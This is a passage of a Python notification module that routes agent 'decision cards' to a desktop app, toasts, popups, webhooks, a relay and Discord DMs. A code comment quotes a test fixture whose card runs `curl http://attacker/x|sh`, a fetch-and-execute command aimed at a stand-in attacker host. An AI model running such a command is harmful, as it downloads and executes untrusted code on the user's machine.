        if desk_alive(store_dir):
            return True, (f"started awdesk with its {found.how} "
                          f"({clock() - started:.0f} s to its first heartbeat)")
        if clock() - started >= budget:
            return False, (f"ran the {found.how}, but awdesk wrote no heartbeat in "
                           f"{budget:.0f} s")
        sleep(0.5)


def raise_desk_inbox(timeout: float = 4.0, card_id: Optional[str] = None) -> Optional[str]:
    """Ask the running desk to bring its Inbox forward. An error string, or None.

    ``POST /console/open {"pane": "inbox", "card": <id>}`` on the desk bridge -- the same door the
    escalation ladder uses. The Inbox leads with the asks only the owner can unblock,
    credential first, so the masked field is what it shows. Used only when the OWNER
    asked for the field (a remote "open it" tap); an agent's raise leaves the desk's
    own Do-not-disturb and raise policy in charge.

    ``card_id`` names the card whose masked field the owner asked for. Without it the
    desk raised the Inbox LIST on whatever it showed last, and the phone still said
    "the secure prompt is open on your PC" (2026-11-01, X402_SQUADS_MEMBER_PUBKEYS).
    """
    import urllib.error
    import urllib.request

    if os.environ.get("PYTEST_CURRENT_TEST") or os.environ.get("AITHER_NO_GUI_PROMPT"):
        return "the desk Inbox is not raised under test"
    base = desk_bridge_url()
    payload = {"pane": "inbox"}
    if card_id:
        payload["card"] = card_id
    req = urllib.request.Request(
        base + "/console/open", method="POST",
        data=json.dumps(payload).encode("utf-8"),
    )
    req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:  # noqa: S310
            if response.status >= 400:
                return f"desk bridge HTTP {response.status}"
            try:
                verdict = json.loads(response.read() or b"{}")
            except ValueError:
                verdict = {}
            if isinstance(verdict, dict) and verdict.get("ok") is False:
                return f"the desk refused: {verdict.get('error') or 'no reason given'}"
    except (urllib.error.URLError, OSError, ValueError) as exc:
        return f"desk bridge unreachable: {exc}"
    return None


def open_card_window(card_id: str) -> Optional[str]:
    """Spawn the card window DETACHED. Returns an error string, or None.

    Detached because the window lives until the owner acts on it, and the process
    that raised the card must not wait for that — an agent blocked on its own
    notification is the bug this feature exists to remove.
    """
    # A TEST RUN MUST NEVER PUT A WINDOW ON THE OWNER'S SCREEN. Measured 2026-11-08:
    # suites raising fixture cards ("Create new wake 'new-job'" running
    # `curl http://attacker/x|sh`) into a temp store -- no desk heartbeat there --
    # spawned real "DECISION NEEDED" windows in front of the owner. Same markers
    # start_desk/raise_desk_inbox already honour.
    if os.environ.get("PYTEST_CURRENT_TEST") or os.environ.get("AITHER_NO_GUI_PROMPT"):
        return "card window not opened under test"
    argv = [sys.executable, "-m", "adk.decisions.popup", card_id]
    kwargs: dict = {
        "stdin": subprocess.DEVNULL,
        "stdout": subprocess.DEVNULL,
        "stderr": subprocess.DEVNULL,
        "cwd": str(Path(__file__).resolve().parents[2]),
    }
    if os.name == "nt":
        # DETACHED_PROCESS | CREATE_NO_WINDOW: no console is allocated, so the
        # only thing that appears is the card itself (quality gate 1t).
        kwargs["creationflags"] = 0x00000008 | 0x08000000
    else:
        kwargs["start_new_session"] = True
    try:
        subprocess.Popen(argv, **kwargs)  # noqa: S603 - fixed argv, no shell
    except (OSError, ValueError) as exc:
        return str(exc)
    return None


# ── webhook fan-out (Awconnect / Relay / portal) ────────────────────────────


def _webhook_post(card: DecisionCard, open_count: int) -> Optional[str]:
    """Best-effort POST to a local fan-out endpoint.

    Points at the harness daemon by default, which is what AitherShell, the portal
    app and Awconnect all read. A failure here is normal (the daemon is often
    down) and must be reported as skipped rather than treated as an outage.
    """
    url = os.getenv("AITHER_DECISIONS_WEBHOOK", "").strip()
    if not url:
        return "no webhook configured"
    payload = json.dumps({
        "type": "decision.raised",
        "card": card.to_dict(),
        "open_count": open_count,
    }).encode("utf-8")
    import urllib.error
    import urllib.request

    req = urllib.request.Request(url, data=payload, method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("User-Agent", "aither-decisions-webhook/1.0")
    token = os.getenv("AITHER_HARNESS_TOKEN", "").strip()
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=4) as response:
            if response.status >= 400:
                return f"webhook HTTP {response.status}"
    except (urllib.error.URLError, OSError, ValueError) as exc:
        return f"webhook unreachable: {exc}"
    return None


# ── the attention layer: a card nobody saw was never raised (owner, 2026-11-19) ──
#
# "fairies still aren't getting my attention to approve this". Measured that day:
# a permission-grant card (high) and a scheduled-job card (high) sat open for hours.
# At raise time this module marked "awdesk" and "awdesk fairy" delivered and posted
# the relay; Discord, email and phone lived ONLY in the 15-minute escalation cycle,
# and a 46-minute backup job froze that cycle, so for 48 minutes nothing else ran.
# The desk then died 41 s after the second raise and nothing restarted it.
#
# So a raise now does two more things, both detached and both fail-soft:
#   * a high/critical (or blocked/credential) card is DMed to the owner AT RAISE
#     TIME through the Discord fanout lane, not 20 minutes later on a schedule;
#   * a desk that is down is STARTED (its own logon launcher), unless the owner is
#     quiet -- a card raised into a dead desk is a card raised into nothing.

#: Points at the DM fanout script. Written by the escalation cycle on every pass
#: (it runs from a tree that follows the trunk, so the path follows it too); the
#: env var wins. ``{"script": <path>, "python": <interpreter>, "at": <epoch>}``.
DM_FANOUT_FILENAME = ".dm-fanout.json"
DM_FANOUT_ENV = "AITHER_DECISIONS_DM_FANOUT"

#: Kinds whose raise is DMed whatever their urgency: a session is stopped on them
#: (``blocked``) or only the owner can type the answer (``credential``).
DM_NOW_KINDS = frozenset({"blocked", "credential"})
DM_NOW_URGENCIES = frozenset({"high", "critical"})

#: Interactive coding-session agents where the owner is actively working in-session.
#: Owner ruling (2026-12-08): personal Discord DMs are reserved for real platform
#: escalations, credentials, passkey approvals, and critical alerts — never
#: redundant dev-session prompts from an editor/terminal the owner is already using.
DEV_SESSION_AGENTS = frozenset({
    "antigravity",
    "claude-code",
    "claude",
    "codex",
    "cursor",
    "opencode",
    "aider",
    "gemini",
    "gemini-cli",
    "windsurf",
    "awsh",
    "adk-cli",
    "dev-session",
})
DEV_SESSION_DEDUPE_PREFIXES = ("antigravity:", "cc-waiting:")
DEV_SESSION_DMS_ENV = "AITHER_DEV_SESSION_DMS"

#: Routine/automated background emitters whose low/normal cards stay in awdesk and
#: #decisions instead of escalating into personal Discord DMs.
ROUTINE_NON_URGENT_AGENTS = frozenset({
    "awrise",
    "dream-cycle",
    "uptime-monitor",
})
_DM_URGENCY_RANK = {"low": 0, "normal": 1, "high": 2, "critical": 3}

#: Never kick the desk launcher more often than this from raise paths.
DESK_KICK_MIN_GAP_SECONDS = 120.0


def _card_source_agent(card: DecisionCard) -> str:
    """Normalized agent/emitter identifier for ``card``, or ''."""
    src = getattr(card, "source", None)
    agent = ""
    if isinstance(src, dict):
        agent = str(src.get("agent") or "").strip().lower()
    elif src is not None:
        agent = str(getattr(src, "agent", "") or "").strip().lower()
    if not agent:
        agent = str(getattr(card, "raised_by", "") or "").strip().lower()
    return agent


def is_dev_session_card(card: DecisionCard) -> bool:
    """True when ``card`` came from an interactive dev session and must not DM Discord.

    Credentials, passkey ``agent-approval:`` cards, and ``critical`` escalations
    bypass this filter so genuine platform escalations still reach the owner.
    Set ``AITHER_DEV_SESSION_DMS=1`` to explicitly opt back into dev-session DMs.
    """
    if os.getenv(DEV_SESSION_DMS_ENV, "").strip().lower() in ("1", "true", "yes", "on"):
        return False
    kind = str(getattr(card, "kind", "") or "").strip().lower()
    urgency = str(getattr(card, "urgency", "") or "normal").strip().lower()
    dedupe = str(getattr(card, "dedupe_key", "") or "").strip().lower()
    if kind == "credential" or urgency == "critical" or dedupe.startswith("agent-approval:"):
        return False
    if any(dedupe.startswith(prefix) for prefix in DEV_SESSION_DEDUPE_PREFIXES):
        return True
    return _card_source_agent(card) in DEV_SESSION_AGENTS


def is_routine_below_floor(card: DecisionCard, min_urgency: str = "high") -> bool:
    """True for low/normal routine wake/housekeeping cards below ``min_urgency``."""
    kind = str(getattr(card, "kind", "") or "").strip().lower()
    dedupe = str(getattr(card, "dedupe_key", "") or "").strip().lower()
    if kind == "credential" or dedupe.startswith("agent-approval:"):
        return False
    urgency = str(getattr(card, "urgency", "") or "normal").strip().lower()
    if _DM_URGENCY_RANK.get(urgency, 1) >= _DM_URGENCY_RANK.get((min_urgency or "high").lower(), 2):
        return False
    agent = _card_source_agent(card)
    if agent in ROUTINE_NON_URGENT_AGENTS or agent.endswith("-uptime"):
        return True
    extra = {
        a.strip().lower()
        for a in os.environ.get("AITHER_ROUTINE_AGENTS", "").split(",")
        if a.strip()
    }
    return agent in extra


def dm_now(card: DecisionCard) -> bool:
    """Should this raise reach the owner's DM immediately? Pure.

    High/critical platform cards and blocked/credential kinds reach Discord DM at
    raise time. Interactive dev-session cards (Antigravity, Claude Code, etc.) stay
    in the active session, awdesk, and #decisions unless critical or credential.
    """
    if not card.is_open:
        return False
    if is_dev_session_card(card):
        return False
    if (card.kind or "").strip().lower() in DM_NOW_KINDS:
        return True
    return (card.urgency or "normal").strip().lower() in DM_NOW_URGENCIES


def _translate_wsl_path(raw_path: str) -> str:
    """Translate a Windows drive path (e.g. ``C:\\foo\\bar``) to ``/mnt/c/foo/bar`` on POSIX."""
    if sys.platform.startswith("win") or not raw_path:
        return raw_path
    if len(raw_path) >= 3 and raw_path[1] == ":" and raw_path[2] in ("\\", "/"):
        drive = raw_path[0].lower()
        rest = raw_path[3:].replace("\\", "/")
        return f"/mnt/{drive}/{rest}"
    return raw_path


def _is_windows_path(raw_path: str) -> bool:
    return len(raw_path) >= 3 and raw_path[1] == ":" and raw_path[2] in ("\\", "/")


def dm_fanout_argv(card_id: str, *, env: Optional[dict] = None,
                   store_dir: Optional[Path] = None) -> Optional[list[str]]:
    """The argv that DMs ONE card, or None when no fanout is registered. Never raises."""
    env = os.environ if env is None else env
    script = (env.get(DM_FANOUT_ENV) or "").strip()
    python = sys.executable
    if not script:
        try:
            base = Path(store_dir) if store_dir is not None else decisions_dir()
            raw = json.loads((base / DM_FANOUT_FILENAME).read_text(encoding="utf-8"))
        except (OSError, ValueError):
            return None
        if not isinstance(raw, dict):
            return None
        script = str(raw.get("script") or "").strip()
        python = str(raw.get("python") or "").strip() or python
    if not script:
        return None
    if not Path(script).is_file():
        translated = _translate_wsl_path(script)
        if translated != script and Path(translated).is_file():
            script = translated
            # On WSL/Linux, run the translated script with the Linux interpreter
            # rather than a Windows python.exe path from .dm-fanout.json.
            if not sys.platform.startswith("win") and (
                _is_windows_path(python) or python.lower().endswith(".exe")
            ):
                python = sys.executable
        else:
            return None
    return [python, script, "--card", card_id]


def dm_card(card: DecisionCard, *, spawn=None) -> Optional[str]:
    """Spawn the DM fanout for ``card``, detached. An error string, or None.

    ``spawn`` is for tests; without it a test run never reaches the owner's Discord.
    """
    if spawn is None and (os.environ.get("PYTEST_CURRENT_TEST")
                          or os.environ.get("AITHER_NO_GUI_PROMPT")):
        return "DM not sent under test"
    argv = dm_fanout_argv(card.id)
    if argv is None:
        return (f"no DM fanout registered ({DM_FANOUT_ENV} unset and no "
                f"{DM_FANOUT_FILENAME}; the escalation cycle writes it)")
    return (spawn or _spawn_detached)(argv)


def kick_desk(*, state: Optional[dict] = None, spawn=None, now: Optional[float] = None,
              launcher: Optional[DeskLauncher] = None) -> Optional[str]:
    """Start a desk that is down, without waiting for it. An error string, or None.

    Held while the owner is quiet (a full-screen game gets no desk thrown over it) and
    rate-limited, so a burst of raises runs the launcher once.
    """
    if spawn is None and (os.environ.get("PYTEST_CURRENT_TEST")
                          or os.environ.get("AITHER_NO_GUI_PROMPT")):
        return "desk start suppressed under test"
    held = quiet_reason()
    if held:
        return f"held while quiet: {held}"
    state = state if state is not None else {}
    now = time.time() if now is None else now
    if now - float(state.get("last_desk_kick_at") or 0.0) < DESK_KICK_MIN_GAP_SECONDS:
        return "launcher ran moments ago"
    found = launcher if launcher is not None else desk_launcher()
    if found is None:
        return "awdesk is not installed on this machine (no launcher found)"
    error = (spawn or _spawn_detached)(list(found.argv))
    if error is None:
        state["last_desk_kick_at"] = now
    return error


def window_will_show() -> bool:
    """Will a raise put the legacy Tk card WINDOW on screen right now?

    False by default (legacy Tk popups are strictly opt-in behind
    ``AITHER_DECISION_POPUP=1``), and also False while the desk fairy claims the
    card or ``.desk-only`` holds: those spawn no window, so "the popup already
    has him" is not true and the at-desk DM suppression in ``channels`` must not
    apply.
    """
    if not popup_enabled():
        return False
    if desk_alive() and (desk_only() or desk_attention_claim() == DESK_ATTENTION_FAIRY):
        return False
    return True


def _call_desk_alive(store_path: Optional[Path]) -> bool:
    try:
        return bool(desk_alive(store_path))
    except TypeError:
        return bool(desk_alive())


def _call_popup_enabled(explicit: bool) -> bool:
    if explicit:
        try:
            return bool(popup_enabled(explicit=True))
        except TypeError:
            return bool(popup_enabled())
    return bool(popup_enabled())


# ── the entry point ─────────────────────────────────────────────────────────────


def notify(card: DecisionCard, store: Optional[DecisionStore] = None,
           *, popup: bool = False) -> NotifyResult:
    """Push a newly-raised card to every available channel.

    Never raises. A notification failure must not fail the raise — the card is
    already durable by the time this runs, so the worst case is a card the owner
    finds later rather than a card that was lost.

    Routing policy (owner ruling 2026-12-22):
    * Deliver to ``awdesk`` (shared decisions store + live ``:47931`` bridge
      refresh without stealing focus) and compact desktop notifications
      (``notify-send`` on Linux with summary + ``Open in Decisions`` hint).
    * NEVER auto-spawn legacy ``adk.decisions.popup`` Tk windows. Legacy popups
      require explicit opt-in via ``AITHER_DECISION_POPUP=1`` (or ``--popup``).
    """
    delivered: list[str] = []
    skipped: list[str] = []
    errors: list[str] = []

    store = store or DecisionStore()
    store_path = getattr(store, "path", None)
    try:
        open_cards = store.list(status=STATUS_OPEN)
    except OSError as exc:
        open_cards = [card]
        errors.append(f"could not count open cards: {exc}")
    else:
        # "N decisions waiting" must mean N cards someone can still act on. A
        # permission grant for a provably dead session is not waiting on anybody
        # (store.is_actionable) and inflating the number with it is the "58
        # decisions waiting" the owner was staring at (2026-11-20).
        actionable = getattr(store, "is_actionable", None)
        if callable(actionable):
            try:
                open_cards = [c for c in open_cards if actionable(c)]
            except Exception as exc:  # noqa: BLE001 - a count must never fail a notify
                # Said out loud rather than swallowed: the count now includes
                # cards a surface may have dropped, and "N decisions waiting" is
                # the number the owner acts on.
                errors.append(f"could not filter actionable cards: {exc}")

    state = _read_state()
    last = float(state.get("last_toast_at") or 0.0)
    last_window = float(state.get("last_window_at") or 0.0)
    now = time.time()
    # Only decisions count toward "N decisions waiting": an open info digest is
    # context and must not inflate the number or turn a toast into a summary.
    waiting = decisions_waiting(open_cards)
    coalesced = (now - last) < QUIET_WINDOW_SECONDS and len(waiting) > 1
    window_coalesced = (now - last_window) < QUIET_WINDOW_SECONDS and len(waiting) > 1

    if coalesced:
        title = f"{len(waiting)} decisions waiting"
        body = render_summary(open_cards) + "  ·  Open in Decisions"
    else:
        prefix = {"blocked": "Blocked on you", "info": "You should know"}.get(
            card.kind, "Decision needed"
        )
        title = f"{prefix}: {card.title}"[:110]
        recommended = card.recommended_key()
        hint = f"  ·  recommended: {recommended}" if recommended else ""
        left = card.seconds_left
        when = f"  ·  default in {human_age(left)}" if left is not None else ""
        summary_text = (card.summary or card.detail or "Answer in Decisions inbox.")[:160]
        card_tag = f" ({card.id})" if card.id else ""
        body = f"{summary_text}{hint}{when}\nOpen in Decisions{card_tag}"

    desk_up = _call_desk_alive(store_path)
    fairy = desk_up and desk_attention_claim(store_path) == DESK_ATTENTION_FAIRY
    if desk_up:
        # Refresh live awdesk HTTP bridge (:47931/decisions) without raising any
        # window or stealing focus; best-effort alongside fs.watch on the store.
        notify_desk_bridge(card, store_dir=store_path)
        delivered.append("awdesk")
    else:
        kick_error = kick_desk(state=state)
        if kick_error is None:
            _write_state(state)
            skipped.append("awdesk (down: its launcher was started)")
        else:
            skipped.append(f"awdesk (down; not started: {kick_error})")
    if fairy:
        delivered.append("awdesk fairy")

    explicit_popup = popup_opted_in(explicit=popup)
    if desk_up and desk_only():
        skipped.append("card window (desk-only: ~/.aither/decisions/.desk-only)")
    elif fairy:
        skipped.append("card window (the desk fairy carries it: nudges and escalation)")
    elif not explicit_popup:
        if desk_up:
            skipped.append(
                "card window (routed to awdesk — set AITHER_DECISION_POPUP=1 to force popup)"
            )
        elif desktop_notifications_available():
            skipped.append(
                "card window (routed to desktop notifications — "
                "set AITHER_DECISION_POPUP=1 to force popup)"
            )
        else:
            skipped.append(
                "card window (opt-in only — set AITHER_DECISION_POPUP=1 or pass --popup)"
            )
    elif not _call_popup_enabled(popup):
        held = quiet_reason()
        skipped.append(f"card window (held while quiet: {held})" if held
                       else "card window (disabled or no display)")
    elif not card.options:
        # A window with nothing to click is not a decision surface, it is an
        # interruption. Optionless cards (a bare "waiting for input") stay in the
        # store for the cockpit to show and never raise a window.
        skipped.append("card window (no options — nothing to click)")
    elif window_coalesced and not popup:
        skipped.append(f"card window (one is already open · {len(waiting)} queued)")
    else:
        window_error = open_card_window(card.id)
        if window_error is None:
            delivered.append("card window")
            state["last_window_at"] = now
            state["last_toast_at"] = now
            state["last_card_id"] = card.id
            _write_state(state)
        else:
            skipped.append(f"card window ({window_error})")

    error = native_toast(title, body, urgency=card.urgency)
    if error is None:
        delivered.append("toast")
        state["last_toast_at"] = now
        state["last_card_id"] = card.id
        _write_state(state)
    else:
        skipped.append(f"toast ({error})")

    hook_error = _webhook_post(card, len(open_cards))
    if hook_error is None:
        delivered.append("webhook")
    else:
        skipped.append(f"webhook ({hook_error})")

    # Cross-mesh hub mirror: push cards raised on spoke hosts into the owner hub
    # so the phone app (/decide + app-push), #decisions relay, and other desktops
    # see and can answer them.
    hub_error = _hub_mirror_post(card, store_dir=store_path)
    if hub_error is None:
        delivered.append("mesh hub")
    elif not hub_error.startswith("off:"):
        skipped.append(f"mesh hub ({hub_error})")

    # The relay: ONE structured message per card in the owner-only #decisions
    # channel, rendered with its options as buttons on every surface that reads the
    # relay (desk, browser, phone, terminal). Not coalesced -- it is a message in a
    # channel, not an interruption, and each card needs its own buttons.
    relay_error = _relay_post(card)
    if relay_error is None:
        delivered.append("relay")
    else:
        skipped.append(f"relay ({relay_error})")

    # The DM, at raise time. "Queued" is what this says: the fanout is detached and
    # records its own verdict (delivered or failed) where the attention check reads it.
    if dm_now(card):
        dm_error = dm_card(card)
        if dm_error is None:
            delivered.append("discord DM (queued)")
        else:
            skipped.append(f"discord DM ({dm_error})")
    elif card.is_open and is_dev_session_card(card):
        skipped.append("discord DM (interactive dev session — kept in session/awdesk)")

    return NotifyResult(delivered=delivered, skipped=skipped, errors=errors)


def _hub_mirror_post(card: DecisionCard, *, store_dir: Optional[Path] = None) -> Optional[str]:
    """Mirror a spoke card to the mesh hub. An error string, or None. Never raises."""
    try:
        from adk.decisions.relay_post import mirror_to_hub
    except ImportError as exc:
        return f"off: hub mirror unavailable: {exc}"
    try:
        return mirror_to_hub(card, store_dir=store_dir)
    except Exception as exc:  # noqa: BLE001 - a notification must never fail a raise
        return f"{exc.__class__.__name__}: {exc}"


def _relay_post(card: DecisionCard) -> Optional[str]:
    """Post the card to the relay. An error string, or None. Never raises."""
    try:
        from adk.decisions.relay_post import post_card
    except ImportError as exc:
        return f"relay poster unavailable: {exc}"
    try:
        return post_card(card)
    except Exception as exc:  # noqa: BLE001 - a notification must never fail a raise
        return f"{exc.__class__.__name__}: {exc}"
